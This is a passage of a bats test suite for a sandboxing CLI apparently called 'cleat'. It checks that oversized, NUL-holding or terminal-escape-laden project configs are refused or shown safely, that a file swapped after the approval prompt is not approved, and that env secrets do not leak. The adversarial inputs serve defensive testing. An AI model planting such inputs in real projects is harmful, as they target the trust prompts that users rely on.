# 25. A macOS runner timed the right launch at 11.2 in the third: 3.9
# apart, so no allowance of the whole launch keeps twice the room on both
# sides. Alone the reader has no fixed cost. Its smaller counts as the floor
# of the host. On the machine of the rounds the right reader took 0.4 to 0.6
# (bash 5.2) and 2.1 to 3.2 (bash 3.2.57) times the floor in 33 runs, the
# mutant 100 and 128. Not measured but estimated: about 5 for the right
# reader on a macOS runner's bash 3.2 and about 44 for the mutant on x86.
# 15 stands three times from both. LIN_TIMES prints its numbers as
# longread.rd.
_section_one() {                         # <file>
  _cleat_section_present "$1" caps > /dev/null || true
}
_read_within() {                         # <larger> <smaller>
  local _LIN_RATIO=15
  _lin_within _section_one "$1" "$2" || return 1
  printf 'read\n'
}

@test "question: a long line of .cleat holds no launch" {
  local p="$TEST_TEMP/longlaunch"
  _door_lift
  ui_utf8
  mkdir -p "$p"
  { printf '[setup]\necho '; head -c 250000 /dev/zero | tr '\0' 'a'; printf '\n'; } > "$p/.cleat"
  _long_line_project "$p-s" 'echo ' a 2500 ''
  cp "$p/.cleat" "$TEST_TEMP/longread.rd"
  cp "$p-s/.cleat" "$TEST_TEMP/longread-s.rd"
  run _read_within "$TEST_TEMP/longread.rd" "$TEST_TEMP/longread-s.rd"
  assert_output "read"
  run _launch_within "$p" "$p-s"
  assert_output "started"
  run cat "$p.out"
  assert_output --partial ".cleat asks for more than fits here. Review it: cleat trust"
  refute_output --partial "aaaaaaaaaa"
}

# Round T fix 2 (R2 of its check): a setup line of backslashes or of C1
# pairs is made safe by one sed, never by a substitution of the shell, so
# neither holds a launch nor cleat trust --show. The bounds are the test's
# own: the mutant is slow, not wrong.
_c1_pairs_file() {                       # <file> <pairs>
  local LC_ALL=C s
  s="$(printf '\302\233')"
  while [[ ${#s} -lt $(( $2 * 2 )) ]]; do s="$s$s"; done
  { printf '[setup]\necho '; printf '%s' "${s:0:$(( $2 * 2 ))}"; printf '\n'; } > "$1"
}

@test "question: a line of backslashes holds no launch and no cleat trust --show" {
  local p="$TEST_TEMP/bslaunch"
  _door_lift
  ui_utf8
  mkdir -p "$p"
  { printf '[setup]\necho '; head -c 250000 /dev/zero | tr '\0' '\\'; printf '\n'; } > "$p/.cleat"
  _long_line_project "$p-s" 'echo ' '\\' 2500 ''
  _long_line_project "$p-t" 'echo ' '\\' 25000 ''
  run _launch_within "$p" "$p-s"
  assert_output "started"
  run cat "$p.out"
  assert_output --partial ".cleat asks for more than fits here. Review it: cleat trust"
  refute_output --partial '\\\\\\\\\\'
  run _launch_within "$p" "$p-t" show
  assert_output "started"
  run cat "$p.out"
  assert_output --partial 'echo \\\\\\\\\\'
}

@test "question: a line of C1 pairs holds no launch and no cleat trust --show" {
  local p="$TEST_TEMP/c1launch"
  _door_lift
  ui_utf8
  mkdir -p "$p"
  _c1_pairs_file "$p/.cleat" 120000
  mkdir -p "$p-s"
  _c1_pairs_file "$p-s/.cleat" 1200
  mkdir -p "$p-t"
  _c1_pairs_file "$p-t/.cleat" 12000
  run _launch_within "$p" "$p-s"
  assert_output "started"
  run cat "$p.out"
  assert_output --partial ".cleat asks for more than fits here. Review it: cleat trust"
  refute_output --partial "$(printf '\302\233')"
  run _launch_within "$p" "$p-t" show
  assert_output "started"
  run cat "$p.out"
  assert_output --partial "echo ??????????"
  refute_output --partial "$(printf '\302\233')"
}

# Round T fix 2 (R5 of its check): the readers trim the blanks of a line
# by _trim_ws, never by a strip as long as the run, so a run of blanks at
# either end holds no launch. A CR is a blank there, though read under IFS
# leaves it.
@test "question: a run of blanks at the end of a line holds no launch" {
  local p c
  _door_lift
  ui_utf8
  for c in ' ' '\r'; do
    p="$TEST_TEMP/blanks$(printf '%s' "$c" | od -An -tx1 | tr -d ' ')"
    mkdir -p "$p"
    { printf '[setup]\necho a'; head -c 250000 /dev/zero | tr '\0' "$(printf "$c")"; printf '\n'; } > "$p/.cleat"
    _long_line_project "$p-s" 'echo a' "$(printf "$c")" 2500 ''
    run _launch_within "$p" "$p-s"
    assert_output "started"
    run cat "$p.out"
    assert_output --partial "echo a"
    refute_output --partial "asks for more than fits here"
  done
  p="$TEST_TEMP/blanks-lead"
  mkdir -p "$p"
  { printf '[setup]\n'; head -c 250000 /dev/zero | tr '\0' ' '; printf 'echo b\n'; } > "$p/.cleat"
  _long_line_project "$p-s" '' ' ' 2500 'echo b'
  run _launch_within "$p" "$p-s"
  assert_output "started"
  run cat "$p.out"
  assert_output --partial "echo b"
}

# The trim itself: both ends, or one, of any blank of the class.
@test "question: the trim of a reader takes the blanks of each end it is asked for" {
  _trim_ws $' \t a b \r\r'
  run printf '[%s]' "$_TRIM_T"
  assert_output "[a b]"
  _trim_ws $' \t a b \r' lead
  run printf '[%s]' "$_TRIM_T"
  assert_output "[a b "$'\r'"]"
  _trim_ws $' \t a b \r' tail
  run printf '[%s]' "$_TRIM_T"
  assert_output "[ "$'\t'" a b]"
  _trim_ws "   "
  run printf '[%s]' "$_TRIM_T"
  assert_output "[]"
  _trim_ws ""
  run printf '[%s]' "$_TRIM_T"
  assert_output "[]"
  _trim_ws "a"
  run printf '[%s]' "$_TRIM_T"
  assert_output "[a]"
  # A text longer than the short path takes the walk, with the same blanks.
  local sp="$(printf '%*s' 70 '')" cr
  cr="$(printf '\r%.0s' $(seq 1 70))"
  _trim_ws "$sp"$'\t'"a b"$'\v'"$cr"
  run printf '[%s]' "$_TRIM_T"
  assert_output "[a b]"
  _trim_ws "$sp"$'\t'"a b"$'\v'"$cr" tail
  run printf '[%s]' "$_TRIM_T"
  assert_output "[$sp"$'\t'"a b]"
}

# U3 of round T2 (S2 of the last check of round T): a short line takes the
# two patterns, not the walk, which sets the locale twice a call and made a
# file of many short indented lines four to five times slower. Measured as
# the CPU time of the same calls against the walk itself, so a loaded
# machine slows both alike.
_trim_cpu_ms() {                         # <function> <text>
  local TIMEFORMAT=%3U i=0 t
  t="$( { time while [[ $i -lt 20000 ]]; do "$1" "$2"; i=$(( i + 1 )); done; } 2>&1 )"
  t="${t//./}"
  printf '%s\n' "$(( 10#$t ))"
}

@test "question: a short line is trimmed by the two patterns, never by the walk" {
  local short walk
  ui_utf8
  _trim_ws " a "
  run printf '[%s]' "$_TRIM_T"
  assert_output "[a]"
  short="$( trap - DEBUG; set +T; _trim_cpu_ms _trim_ws " a " )"
  walk="$( trap - DEBUG; set +T; _trim_cpu_ms _trim_walk " a " )"
  run test $(( short * 10 )) -lt $(( walk * 6 ))
  assert_success
}

@test "question: a launch stops building rows at the height of the window" {
  local f
  _door_lift
  f="$(_prop_file "[setup]\necho $(head -c 20000 /dev/zero | tr '\0' 'a')\n")"
  _is_tty() { return 0; }
  _term_size() { printf '30 80'; }
  _cfg_frame_rows "$TEST_TEMP/askp" "$f" /dev/null/x first "" "" "" "$_CFG_FRAME_LIMIT"
  run printf '%s\n' "$_CFG_FRAME_N"
  assert_output "31"
  run _ask "$f" first <<< "y"
  assert_equal "$status" 2
  assert_output --partial ".cleat asks for more than fits here. Review it: cleat trust"
  refute_output --partial "Apply it"
  refute_output --partial "aaaaaaaaaa"
  # cleat trust builds every row and asks.
  _cfg_frame_rows "$TEST_TEMP/askp" "$f" /dev/null/x first "" "" "" 0
  run printf '%s\n' "$_CFG_FRAME_OVER"
  assert_output "0"
}

@test "question: docker is amber with the words of the summary, other caps are not" {
  local amber f
  amber="$(printf '%b' "$AMBER")"
  f="$(_prop_file '[caps]\ngit\ndocker\n')"
  run _ask "$f" first <<< "n"
  assert_output --partial "${amber}docker (breaks isolation)"
  refute_output --partial "${amber}git"
}

# F3 of the check of round C and Y4 of the lead's rulings: a box section
# that grants a capability is named in the headline.
# T5 of round T (side b F3 of the check of round Q): every label of the frame
# is followed by a space at least, its value from column 21. The table of
# labels is read, not one row.
@test "question: every label of the frame stands apart from its value" {
  local l bad=""
  while IFS= read -r l; do
    [[ ${#l} -le 15 ]] || bad+="too long: $l"$'\n'
    _CFG_ROWS=""
    _cfg_row "$l" "VALUE"
    run sed $'s/\033\\[[0-9;]*m//g' <<< "${_CFG_ROWS%$'\n'}"
    [[ "$output" == "    $l "*VALUE && "${output:20}" == VALUE ]] || bad+="row: $output"$'\n'
  done <<< "$_CFG_ROW_LABELS"
  run printf '%s' "$bad"
  assert_output ""
  # And the frame takes its labels from the table.
  run _ask "$(_prop_file '[caps]\ngit\n[fork]\nexclude = a\n')" changed "$(printf '[caps]\ndocker\n[fork]\nexclude = b\n' > "$TEST_TEMP/c5"; printf '%s' "$TEST_TEMP/c5")" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Excludes gone   b"
}

# T7 of round T (side b F5): the three receipts fold inside the window under
# their own words, as every other line of the frame does.
@test "question: the receipts fold under their words in a narrow window" {
  local t
  _is_tty() { return 0; }
  _term_size() { printf '40 40'; }
  for t in "Applied. Undo with: cleat untrust" "Not applied. The box starts without it." "Kept the approved .cleat. The changes stay in the file."; do
    run _cfg_receipt "$t"
    run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
    run _frame_rows_bad "$(printf '%s\n' "$output" | sed 's/^  ▸ /    /')" 40
    assert_output ""
  done
  run _cfg_receipt "Not applied. The box starts without it."
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line --index 0 "  ▸ Not applied. The box starts without"
  assert_line --index 1 "    it."
}

@test "question: a box section that grants docker is named in the headline" {
  local f amber
  amber="$(printf '%b' "$AMBER")"
  f="$(_prop_file '[box.dev.caps]\ndocker\nssh\n')"
  run _ask "$f" first <<< "n"
  assert_output --partial "asks for more than a plain box, its boxes also get ${amber}docker"
  run _ask "$f" changed /dev/null/x <<< "n"
  assert_output --partial "changed since you approved it, its boxes also get ${amber}docker"
  # A box section that grants nothing adds no clause: its row says none.
  f="$(_prop_file '[box.dev.caps]\n[resources]\nmemory = 2g\n')"
  run _ask "$f" first <<< "n"
  refute_output --partial "its boxes also get"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_line "    Host access     none"
}

@test "cmd_trust: a box section that grants docker is named in the headline" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[box.dev.caps]\ndocker\n' > "$p/.cleat"
  _person
  run cmd_trust "$p" <<< "n"
  assert_success
  assert_output --partial "its boxes also get $(printf '%b' "$AMBER")docker"
}

@test "question: a box section that grants more than the bare list is named in the headline" {
  local f amber
  amber="$(printf '%b' "$AMBER")"
  f="$(_prop_file '[caps]\nssh\n[box.dev.caps]\ndocker\nssh\n')"
  run _ask "$f" first <<< "n"
  assert_output --partial "its boxes also get ${amber}docker"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "asks for more than a plain box, its boxes also get docker"
  refute_output --partial "also get docker, ssh"
  # A box section that grants nothing beyond the bare list adds no clause.
  f="$(_prop_file '[caps]\nssh\ndocker\n[box.dev.caps]\ndocker\n')"
  run _ask "$f" first <<< "n"
  refute_output --partial "its boxes also get"
}

@test "cmd_trust: a box section that grants more than the bare list is named in the headline" {
  local p="$TEST_TEMP/proj"
  mkdir -p "$p"
  printf '[caps]\nssh\n[box.dev.caps]\ndocker\n' > "$p/.cleat"
  _person
  run cmd_trust "$p" <<< "n"
  assert_success
  assert_output --partial "its boxes also get $(printf '%b' "$AMBER")docker"
  printf '[caps]\nssh\ndocker\n[box.dev.caps]\nssh\n' > "$p/.cleat"
  run cmd_trust "$p" <<< "n"
  refute_output --partial "its boxes also get"
}

@test "question: a key typed before it is drained first (J5)" {
  local f
  f="$(_prop_file '[caps]\ngit\n')"
  _ui_drain() { echo DRAINED-BEFORE-ASK; }
  run _ask "$f" first <<< "n"
  assert_output --partial "DRAINED-BEFORE-ASK"$'\n'"    Apply it?"
}

# ── One snapshot: what is approved is what was shown ───────────────────────

@test "question: a file swapped between the question and the yes approves what was shown" {
  local p="$TEST_TEMP/project"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  unset CLEAT_TRUST_PROJECT
  _person
  # The question waits while the file is rewritten, then the person says yes.
  _ui_ask() { printf '[caps]\ndocker\nssh\n[resources]\nmemory = 8g\n' > "$p/.cleat"; return 0; }
  run resolve_caps "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    Host access     git"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
}

@test "question: the frame and the copy take the one snapshot, a file rewritten before the frame is not shown" {
  local p="$TEST_TEMP/shown2"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  unset CLEAT_TRUST_PROJECT
  _person
  # The box rewrites the file after the snapshot, before the frame is drawn.
  _cfg_fingerprint() { printf '[caps]\ndocker\n' > "$p/.cleat"; printf 'fp'; }
  run resolve_caps "$p" <<< "y"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    Host access     git"
  refute_output --partial "docker"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
}

@test "question: a setup script swapped between the question and the yes is not approved" {
  local p="$TEST_TEMP/project2"
  mkdir -p "$p"
  printf '[setup]\nscript ./prov.sh\n' > "$p/.cleat"
  printf 'echo shown\n' > "$p/prov.sh"
  unset CLEAT_TRUST_PROJECT
  _person
  _ui_ask() { printf 'echo swapped\n' > "$p/prov.sh"; return 0; }
  run resolve_caps "$p"
  assert_output --partial "echo shown"
  # The approved hash is the shown payload's, so the swapped script does not
  # run: its payload has another hash.
  run _cfg_setup_approved "$p" "$(_setup_payload_hash "$(_build_setup_payload "$p" main)")"
  assert_failure
  printf 'echo shown\n' > "$p/prov.sh"
  run _cfg_setup_approved "$p" "$(_setup_payload_hash "$(_build_setup_payload "$p" main)")"
  assert_success
}

@test "question: a no is remembered for that proposal, a change of the file asks again (B-21)" {
  local p="$TEST_TEMP/nag"
  mkdir -p "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  unset CLEAT_TRUST_PROJECT
  _person
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "    Apply it? [y/N]"
  assert_output --partial "  ▸ Not applied. The box starts without it."
  # The same proposal: not asked again, one dim line names cleat trust.
  _CFG_DONE=""
  run resolve_caps "$p" <<< "y"
  refute_output --partial "Apply it"
  assert_output --partial ".cleat has changes you declined. Review them: cleat trust"
  run _project_caps_file "$p"
  assert_output "/dev/null/cleat-no-approval"
  # A comment or a reorder is the same proposal.
  printf '# mine\n[caps]\ndocker\n' > "$p/.cleat"
  _CFG_DONE=""
  run resolve_caps "$p" <<< "y"
  refute_output --partial "Apply it"
  # Another proposal is asked about.
  printf '[caps]\ndocker\ngit\n' > "$p/.cleat"
  _CFG_DONE=""
  run resolve_caps "$p" <<< "n"
  assert_output --partial "Apply it"
  # cleat trust asks past the memo and its yes clears it.
  run cmd_trust "$p" <<< "y"
  assert_success
  run test -e "$(_cfg_dir "$p"; printf '%s' "$_CFG_D")/declined"
  assert_failure
  _CFG_DONE=""
  resolve_caps "$p" > /dev/null 2>&1
  run cap_is_active docker
  assert_success
}

@test "question: a no on a changed file keeps the approved copy" {
  local p="$TEST_TEMP/keep"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ndocker\n' > "$p/.cleat"
  unset CLEAT_TRUST_PROJECT
  _person
  run resolve_caps "$p" <<< "n"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "  ▸ This project's .cleat changed since you approved it"
  assert_output --partial "    Added           docker (breaks isolation)"
  assert_output --partial "    Removed         git"
  assert_output --partial "  ▸ Kept the approved .cleat. The changes stay in the file."
  _CFG_DONE=""
  resolve_caps "$p" < /dev/null > /dev/null 2>&1
  run cap_is_active git
  assert_success
  run cap_is_active docker
  assert_failure
}

@test "question: an unknown project cap is warned about and never reaches the question" {
  local p="$TEST_TEMP/unk"
  mkdir -p "$p"
  printf '[caps]\ngit\nfoo\n' > "$p/.cleat"
  unset CLEAT_TRUST_PROJECT
  _person
  resolve_caps "$p" > "$TEST_TEMP/unk.out" 2>&1 <<< "y"
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/unk.out"
  assert_output --partial "Ignoring unknown capability"
  assert_output --partial "foo"
  assert_output --partial "    Host access     git"
  refute_output --partial "git, foo"
  run cap_is_active foo
  assert_failure
  run cap_is_active git
  assert_success
}

@test "trust: the unknown-cap warning names at most three names of 32 characters" {
  local p="$TEST_TEMP/unk5" long a32 a33
  mkdir -p "$p"
  long="$(printf 'a%.0s' $(seq 1 100))"
  a32="$(printf 'a%.0s' $(seq 1 32))"
  a33="${a32}a"
  printf '[caps]\none\n%s\nthree\nfour\nfive\n' "$long" > "$p/.cleat"
  _is_interactive() { return 1; }
  run resolve_caps "$p"
  assert_success
  assert_output --partial "one, $a32, three"
  refute_output --partial "$a33"
  refute_output --partial "four"
  assert_output --partial "(+2 more)"
}

@test "trust: the unknown-cap warning prints once per launch" {
  local p="$TEST_TEMP/unkonce"
  mkdir -p "$p"
  printf '[caps]\nfoo\n' > "$p/.cleat"
  _is_interactive() { return 1; }
  resolve_caps "$p" > "$TEST_TEMP/uo1" 2>&1
  resolve_caps "$p" > "$TEST_TEMP/uo2" 2>&1
  run grep -c "Ignoring unknown capability" "$TEST_TEMP/uo1" "$TEST_TEMP/uo2"
  assert_line "$TEST_TEMP/uo1:1"
  assert_line "$TEST_TEMP/uo2:0"
}

@test "trust: a known-only cap set keeps its v1.5.3 hash" {
  # The upgrade compares a row of v1.6 with this hash: it is md5 of the
  # comma-joined sorted names, as it always was.
  local p="$TEST_TEMP/stable"
  mkdir -p "$p"
  printf '[caps]\nssh\ngit\n' > "$p/.cleat"
  run _hash_cleat_caps "$p/.cleat" main
  assert_output "$(printf 'git,ssh' | _md5 | awk '{print $1}')"
}

@test "trust: unsafe-rm does not count toward the caps trust hash" {
  local p="$TEST_TEMP/urmhash" h
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  h="$(_hash_cleat_caps "$p/.cleat" main)"
  printf '[caps]\ngit\nunsafe-rm\n' > "$p/.cleat"
  run _hash_cleat_caps "$p/.cleat" main
  assert_output "$h"
}

@test "trust: no known cap name can hold the hash separator" {
  local k
  for k in "${KNOWN_CAPS[@]}"; do
    run bash -c '[[ "$1" =~ ^[a-z][a-z0-9-]*$ ]]' _ "$k"
    assert_success
  done
}

@test "trust: a .cleat over 256 KiB is refused whole and nothing of it applies" {
  local p="$TEST_TEMP/big"
  mkdir -p "$p"
  { printf '[caps]\ngit\n#'; head -c 262144 /dev/zero | tr '\0' a; printf '\ndocker\n'; } > "$p/.cleat"
  export CLEAT_TRUST_PROJECT=1
  resolve_caps "$p" > "$TEST_TEMP/big.out" 2>&1
  run cap_is_active git
  assert_failure
  run cap_is_active docker
  assert_failure
  run cat "$TEST_TEMP/big.out"
  assert_output --partial ".cleat is larger than a project config may be. It is not read."
  assert_output --partial "Limits: 64 KB, 1000 lines, 2 KB a line, 32 box sections, 32 script lines."
  # The user's own global config is not measured by the door: it keeps
  # the bound of 256 KiB alone.
  { printf '[caps]\ngit\n#'; head -c 262144 /dev/zero | tr '\0' a; printf '\n'; } > "$CLEAT_GLOBAL_CONFIG"
  run _config_snapshot "$CLEAT_GLOBAL_CONFIG"
  assert_failure 1
  { printf '[caps]\ngit\n#'; head -c 70000 /dev/zero | tr '\0' a; printf '\n'; } > "$CLEAT_GLOBAL_CONFIG"
  run _config_snapshot "$CLEAT_GLOBAL_CONFIG"
  assert_success
}

# U1 of round T2: a .cleat over a limit of the door is refused whole, as one
# that cannot be read: one amber line and one dim row, nothing of it
# applies, the approved copy runs and nothing is asked. cleat trust and
# --show say the same and approve nothing. Off a terminal the same two
# lines, readonly none.
_door_over_lines() {                     # <name>
  printf '  ! %s is larger than a project config may be. It is not read.\n' "$1"
  printf '    Limits: 64 KB, 1000 lines, 2 KB a line, 32 box sections, 32 script lines.'
}

@test "door: a .cleat over a limit is refused whole at a launch, off a terminal, readonly and in cleat trust" {
  local p="$TEST_TEMP/door1" i
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  { printf '[caps]\ngit\ndocker\n'; for i in $(seq 1 1000); do printf '# c\n'; done; } > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  resolve_caps "$p" <<< "y" > "$TEST_TEMP/door1.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/door1.out"
  assert_output "$(_door_over_lines .cleat)"
  run cap_is_active git
  assert_success
  run cap_is_active docker
  assert_failure
  _CFG_DONE=""
  _is_interactive() { return 1; }
  _is_tty() { return 1; }
  run resolve_caps "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "$(_door_over_lines .cleat)"
  _CFG_DONE=""
  run resolve_caps "$p" readonly
  assert_output ""
  _person
  run cmd_trust "$p" <<< "y"
  assert_failure
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "$(_door_over_lines .cleat)"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "$(_door_over_lines .cleat)"
  refute_output --partial "docker"
}

# An env file over a limit is refused whole the same way, named as it is:
# none of its lines pass, its names change nothing, nothing is asked and
# cleat trust approves nothing.
@test "door: an env file over a limit is refused whole and named as it is" {
  local p="$TEST_TEMP/door2" i
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  { printf 'FOO=bar\nDOOR_HOST_NAME\n'; for i in $(seq 1 1000); do printf '# c\n'; done; } > "$p/.cleat.env"
  cp "$p/.cleat.env" "$p/.cleat.ci.env"
  export DOOR_HOST_NAME=secret
  _person
  _term_size() { printf '30 80'; }
  resolve_caps "$p" <<< "y" > "$TEST_TEMP/door2.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/door2.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/door2.out"
  assert_output "$(_door_over_lines .cleat.env)"
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  refute_output --partial "FOO=bar"
  refute_output --partial "secret"
  run cmd_trust "$p" <<< "y"
  assert_failure
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "$(_door_over_lines .cleat.env)"
  run _copy_of "$p"
  assert_failure
  printf '[caps]\ngit\n' > "$p/.cleat"
  run cmd_trust --show "$p"
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output --partial "$(_door_over_lines .cleat.env)"
  rm -f "$p/.cleat"
  # A box's own env file, named as it is.
  _BOX=ci
  _CFG_DONE=""
  _WARNED_PROJECT_ENV=""
  resolve_caps "$p" <<< "y" > "$TEST_TEMP/door2b.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/door2b.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/door2b.out"
  assert_output "$(_door_over_lines .cleat.ci.env)"
}

# W1 of round H: a config that holds a NUL byte is refused whole with words
# of its own. It is no larger than a config may be, so the words of the
# limits named nothing a person could act on. A file of NULs alone and an
# env file that holds one take the same path.
_door_nul_lines() {                      # <name>
  printf '  ! %s holds a NUL byte. It is not read.\n' "$1"
  printf '    A project config is plain text.'
}

@test "door: a config that holds a NUL byte is named so and refused whole" {
  local p="$TEST_TEMP/doornul"
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  printf '[caps]\ngit\n\000docker\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  resolve_caps "$p" <<< "y" > "$TEST_TEMP/doornul.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/doornul.out"
  assert_output "$(_door_nul_lines .cleat)"
  run cap_is_active docker
  assert_failure
  run cap_is_active git
  assert_success
  run cmd_trust "$p" <<< "y"
  assert_failure
  run sed $'s/\033\\[[0-9;]*m//g' <<< "$output"
  assert_output "$(_door_nul_lines .cleat)"
  run _copy_of "$p"
  assert_output "$(printf '[caps]\ngit')"
  # NULs alone.
  head -c 300 /dev/zero > "$p/.cleat"
  _CFG_DONE=""
  resolve_caps "$p" <<< "y" > "$TEST_TEMP/doornul2.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/doornul2.out"
  assert_output "$(_door_nul_lines .cleat)"
  run cap_is_active git
  assert_success
  # An env file.
  printf '[caps]\ngit\n' > "$p/.cleat"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf 'FOO=bar\n\000\n' > "$p/.cleat.env"
  _CFG_DONE=""
  resolve_caps "$p" <<< "y" > "$TEST_TEMP/doornul3.out" 2>&1
  resolve_env_args "$p" >> "$TEST_TEMP/doornul3.out" 2>&1
  run sed $'s/\033\\[[0-9;]*m//g' "$TEST_TEMP/doornul3.out"
  assert_output "$(_door_nul_lines .cleat.env)"
  run printf '%s\n' "${_RESOLVED_ENV_ARGS[@]+"${_RESOLVED_ENV_ARGS[@]}"}"
  refute_output --partial "FOO=bar"
}

# The programs one call starts, by name, one per line into <log>: every
# program of PATH is reached through a shim that writes its name and runs
# the real one. A command run by an absolute path is not counted. The call
# runs in a child with its input from /dev/null and its output dropped.
_count_programs() {                      # <log> <command...>
  local log="$1" shim="$TEST_TEMP/count-shim" d f real="$PATH"
  shift
  if [[ ! -d "$shim" ]]; then
    mkdir -p "$shim"
    printf '#!/bin/sh\necho "${0##*/}" >> "$COUNT_LOG"\nPATH="$COUNT_REAL_PATH" exec "${0##*/}" "$@"\n' > "$TEST_TEMP/count-one"
    chmod +x "$TEST_TEMP/count-one"
    local IFS=:
    for d in $real; do
      for f in "$d"/*; do
        [[ -f "$f" && -x "$f" && ! -e "$shim/${f##*/}" ]] || continue
        ln -s "$TEST_TEMP/count-one" "$shim/${f##*/}"
      done
    done
    unset IFS
  fi
  : > "$log"
  (
    trap - DEBUG
    set +T
    export COUNT_LOG="$log" COUNT_REAL_PATH="$real"
    PATH="$shim:$real"
    hash -r
    "$@" < /dev/null > /dev/null 2>&1
  ) || true
}

# W3 of round H: a common launch of an approved, unchanged ten-line .cleat
# with an env file came back from a quarter to a third slower than at round
# Q (9f1f231) to a little faster. It is held by the programs it starts,
# never by a time. strace on Linux counted 166 programs at 9f1f231, 203 at
# the tip before W3 and 134 after it. The shims below count the programs
# the CLI starts itself: at 9f1f231 98 and 11 stat, before W3 129 and 19
# stat, after it 81 and 11 stat. The bound is the count after W3, so a
# program more fails. A stat may be tried up to four times where the first
# form of its arguments is not the host's (BSD stat), so stat is held
# apart, at four times its count where GNU stat is not there.
_COUNT10_OTHERS=81
_COUNT10_STATS=11
@test "door: a common launch of a ten-line approved .cleat starts no more programs than at round Q" {
  local p="$TEST_TEMP/count10" i
  mkdir -p "$p"
  { printf '[caps]\ngit\nssh\n[resources]\nmemory = 8g\n[setup]\n'; for i in 1 2 3 4; do printf 'echo line %s\n' "$i"; done; } > "$p/.cleat"
  printf 'FOO=bar\n' > "$p/.cleat.env"
  approve_cleat "$p"
  _person
  _term_size() { printf '30 80'; }
  # The first resolve of a process does the work of the upgrade once.
  ( _CFG_DONE=""; resolve_caps "$p" < /dev/null > /dev/null 2>&1 ) || true
  _CFG_DONE=""
  _count_programs "$TEST_TEMP/count10.log" resolve_caps "$p"
  run grep -vc '^stat$' "$TEST_TEMP/count10.log"
  run test "$output" -le "$_COUNT10_OTHERS"
  assert_success
  run grep -c '^stat$' "$TEST_TEMP/count10.log"
  if stat -c %s / > /dev/null 2>&1; then
    run test "$output" -le "$_COUNT10_STATS"
  else
    run test "$output" -le "$(( _COUNT10_STATS * 4 ))"
  fi
  assert_success
  # Something was counted: the shim is on the path the call took.
  run grep -c '^awk$' "$TEST_TEMP/count10.log"
  run test "$output" -ge 1
  assert_success
}

# An env file over a limit after its names were approved: the frame of a
# change of .cleat says nothing of them and a yes keeps them approved.
@test "door: an env file over a limit changes no approved name" {
  local p="$TEST_TEMP/door3" i
  mkdir -p "$p"
  printf '[caps]\nenv\n' > "$CLEAT_GLOBAL_CONFIG"
  printf '[caps]\ngit\n' > "$p/.cleat"
  printf 'DOOR_NAME_A\n' > "$p/.cleat.env"
  approve_cleat "$p"
  { printf 'DOOR_NAME_B\n'; for i in $(seq 1 1000); do printf '# c\n'; done; } > "$p/.cleat.env"
  printf '[caps]\ngit\nssh\n' > "$p/.cleat"
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "y"
  assert_output --partial "Added"
  refute_output --partial "Variables"
  refute_output --partial "DOOR_NAME"
  run _cfg_env_names "$p" .cleat.env
  assert_output "DOOR_NAME_A"
}

# An approved copy over a limit, which only an earlier build could write,
# is no approval: the project is asked about as one first seen.
@test "door: an approved copy over a limit reads as no approval" {
  local p="$TEST_TEMP/door4" i
  mkdir -p "$p"
  printf '[caps]\ngit\n' > "$p/.cleat"
  approve_cleat "$p"
  run _cfg_has_copy "$p"
  assert_success
  _cfg_dir "$p"
  { printf '[caps]\ngit\n'; for i in $(seq 1 1000); do printf 'ssh\n'; done; } > "$_CFG_D/config"
  _CFG_COPY_SEEN=""
  run _cfg_has_copy "$p"
  assert_failure
  resolve_caps "$p" readonly > /dev/null 2>&1
  run cap_is_active git
  assert_failure
  _CFG_DONE=""
  _person
  _term_size() { printf '30 80'; }
  run resolve_caps "$p" <<< "n"
  assert_output --partial "This project's .cleat asks for more than a plain box"
  refute_output --partial "ssh"
}

# A4 of round T2's check: the canonical form can be larger than the file it
